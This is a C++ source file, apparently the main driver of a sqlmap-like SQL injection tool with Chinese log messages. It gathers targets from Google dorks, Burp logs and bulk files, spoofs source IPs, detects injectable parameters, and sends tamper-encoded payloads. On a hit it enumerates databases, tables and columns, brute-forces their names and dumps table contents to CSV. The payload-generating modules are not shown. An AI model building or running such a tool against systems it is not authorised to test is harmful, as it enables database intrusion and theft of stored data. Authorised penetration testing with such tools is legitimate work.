// ==============================================
// 全局强制修复 CURL + VS2022 兼容性错误
// ==============================================
#ifdef _MSC_VER
#pragma once
#pragma warning(disable:4005)
#pragma warning(disable:4996)

#undef  CURL_DEPRECATED
#define CURL_DEPRECATED

#undef  CURL_DISABLE_DEPRECATED
#define CURL_DISABLE_DEPRECATED
#endif

#define _CRT_SECURE_NO_WARNINGS
#define CURL_NO_OLDIES
#include "Config.h"
#include "ArgParser.h"
#include "Utils.h"
#include "Log.h"
#include "TargetHandler.h"
#include "HttpRequest.h"
#include "Optimize.h"
#include "InjectCore.h"
#include "Detection.h"
#include "InjectTech.h"
#include "FingerPrint.h"
#include "Enumerate.h"
#include "BruteForce.h"
#include "ParamDetect.h"
#include <curl/curl.h>
#include <iostream>

bool IsHeaderParam(const std::string& param)
{
    return param.substr(0, 8) == "HEADER::";
}

int main(int argc, char* argv[])
{
    Log::InitLog("SqlmapScanLog");
    Log::PrintConsole(LOG_INFO, "===== C++ SqlmapCpp 渗透扫描工具启动 =====");
    SqlmapConfig runCfg;
    curl_global_init(CURL_GLOBAL_ALL);

    ArgParser::ParseArgs(argc, argv, runCfg);
    std::vector<std::string> scanTargets;

    if (!runCfg.url.empty()) scanTargets.push_back(runCfg.url);
    if (!runCfg.bulkTargetFile.empty()) scanTargets = TargetHandler::ParseBulkFile(runCfg.bulkTargetFile);
    if (!runCfg.burpLogFile.empty()) scanTargets = TargetHandler::ParseBurpLog(runCfg.burpLogFile);
    if (!runCfg.requestFile.empty()) TargetHandler::LoadRequestFile(runCfg.requestFile, runCfg);
    if (!runCfg.configIniFile.empty()) TargetHandler::ParseConfigIni(runCfg.configIniFile, runCfg);
    if (!runCfg.googleDork.empty()) scanTargets = TargetHandler::ParseGoogleDork(runCfg.googleDork);

    if (scanTargets.empty())
    {
        Log::PrintConsole(LOG_ERROR, "未配置任何扫描目标，程序退出");
        curl_global_cleanup();
        return -1;
    }

    for (auto& target : scanTargets)
    {
        runCfg.url = target;
        Log::PrintConsole(LOG_INFO, "开始扫描目标：" + target);

        if (runCfg.autoDetectParam)
        {
            ParamDetect::FullParamDetect(runCfg);
            if (!runCfg.detectParams.empty())
            {
                Log::PrintConsole(LOG_INFO, "自动探测到可控参数：");
                for (auto& p : runCfg.detectParams)
                    Log::PrintConsole(LOG_INFO, " - " + p);
                runCfg.injectCloseChar = ParamDetect::DetectCloseChar(runCfg, runCfg.detectParams[0]);
                Log::PrintConsole(LOG_INFO, "识别注入闭合符号：[" + runCfg.injectCloseChar + "]");
            }
        }

        if (runCfg.enableFakeIp)
        {
            std::string currIp;
            if (runCfg.randomFakeIp) currIp = Utils::GenRandomIPv4();
            else if (!runCfg.ipPoolData.empty()) currIp = runCfg.ipPoolData[runCfg.currentIpPos % runCfg.ipPoolData.size()];
            else currIp = runCfg.fixedFakeIp;
            Log::PrintConsole(LOG_INFO, "当前使用伪造IP：" + currIp);
        }

        std::string originResponse = HttpRequest::SendRequest(runCfg);
        DBType dbType = DB_UNKNOWN;
        if (runCfg.runFingerPrint)
        {
            dbType = FingerPrint::ScanDbFinger(runCfg);
            Log::PrintConsole(LOG_INFO, "识别后端数据库类型：" + FingerPrint::GetDbTypeName(dbType));
        }

        Detection::AdjustPayloadByLevelRisk(runCfg);
        InjectTech::ParseTechFlag(runCfg);
        auto testPayloads = InjectCore::GenFullPayloads(runCfg, dbType, runCfg.injectCloseChar);
        bool hasVuln = false;

        for (auto& testParam : runCfg.detectParams)
        {
            for (auto& pay : testPayloads)
            {
                std::string wrapPay = InjectCore::WrapPayload(pay, runCfg, runCfg.injectCloseChar);
                std::string finalPay = InjectCore::TamperEncodePayload(wrapPay, runCfg);
                SqlmapConfig tempCfg = runCfg;

                if (IsHeaderParam(testParam))
                {
                    std::string hKey = testParam.substr(8);
                    tempCfg.extraHeaders.push_back(hKey + ": " + finalPay);
                }
                else if (!tempCfg.postData.empty())
                {
                    tempCfg.postData = ParamDetect::ReplaceParamPayload(tempCfg.postData, testParam, finalPay);
                }
                else
                {
                    tempCfg.url = ParamDetect::ReplaceParamPayload(tempCfg.url, testParam, finalPay);
                }

                std::string injectResp = HttpRequest::SendRequest(tempCfg);
                if (Detection::CheckInjectVuln(originResponse, injectResp, runCfg))
                {
                    Log::PrintConsole(LOG_SUCCESS, "参数【" + testParam + "】存在SQL注入漏洞");
                    hasVuln = true;
                    goto endScanCheck;
                }
            }
        }
    endScanCheck:
        if (!hasVuln)
        {
            Log::PrintConsole(LOG_WARN, "当前目标未检测到注入漏洞，跳过后续枚举");
            continue;
        }

        if (runCfg.fetchDbBanner)
        {
            std::string ver = Enumerate::FetchDbVersion(runCfg);
            Log::PrintConsole(LOG_INFO, "数据库版本信息：" + ver);
        }
        if (runCfg.fetchCurrentUser)
        {
            std::string user = Enumerate::FetchCurrentUser(runCfg);
            Log::PrintConsole(LOG_INFO, "当前数据库账号：" + user);
        }
        if (runCfg.fetchCurrentDb)
        {
            std::string currDb = Enumerate::FetchCurrentDatabase(runCfg);
            Log::PrintConsole(LOG_INFO, "当前操作数据库：" + currDb);
        }

        std::vector<std::string> allDb;
        if (runCfg.enumAllDb)
        {
            allDb = Enumerate::EnumAllDatabase(runCfg, dbType);
            Log::PrintConsole(LOG_INFO, "枚举获取数据库列表：");
            for (auto& d : allDb) Log::PrintConsole(LOG_INFO, " - " + d);
        }

        if (runCfg.enumTable && !runCfg.operateDb.empty())
        {
            auto tableList = Enumerate::EnumTableByDb(runCfg.operateDb, runCfg, dbType);
            Log::PrintConsole(LOG_INFO, "目标库数据表列表：");
            for (auto& t : tableList) Log::PrintConsole(LOG_INFO, " - " + t);
        }

        if (runCfg.bruteCommonTable && !runCfg.operateDb.empty())
        {
            auto bruteTbl = BruteForce::BruteCommonTable(runCfg, runCfg.operateDb, dbType);
            Log::PrintConsole(LOG_INFO, "暴力枚举存在的数据表：");
            for (auto& t : bruteTbl) Log::PrintConsole(LOG_INFO, " - " + t);
        }

        if (runCfg.bruteCommonColumn && !runCfg.operateTable.empty())
        {
            auto bruteCol = BruteForce::BruteCommonColumn(runCfg, runCfg.operateTable, dbType);
            Log::PrintConsole(LOG_INFO, "暴力枚举存在的字段：");
            for (auto& c : bruteCol) Log::PrintConsole(LOG_INFO, " - " + c);
        }

        if (runCfg.dumpTableData && !runCfg.operateDb.empty() && !runCfg.operateTable.empty())
        {
            Log::PrintConsole(LOG_INFO, "开始二分盲注脱库并解析加密数据...");
            auto dumpData = Enumerate::DumpTableContent(runCfg.operateDb, runCfg.operateTable, runCfg, dbType);
            Log::PrintConsole(LOG_SUCCESS, "数据表脱库解析完成，已生成CSV文件");
        }
    }

    curl_global_cleanup();
    Log::PrintConsole(LOG_INFO, "所有扫描任务执行完毕");
    Log::CloseLog();
    return 0;
}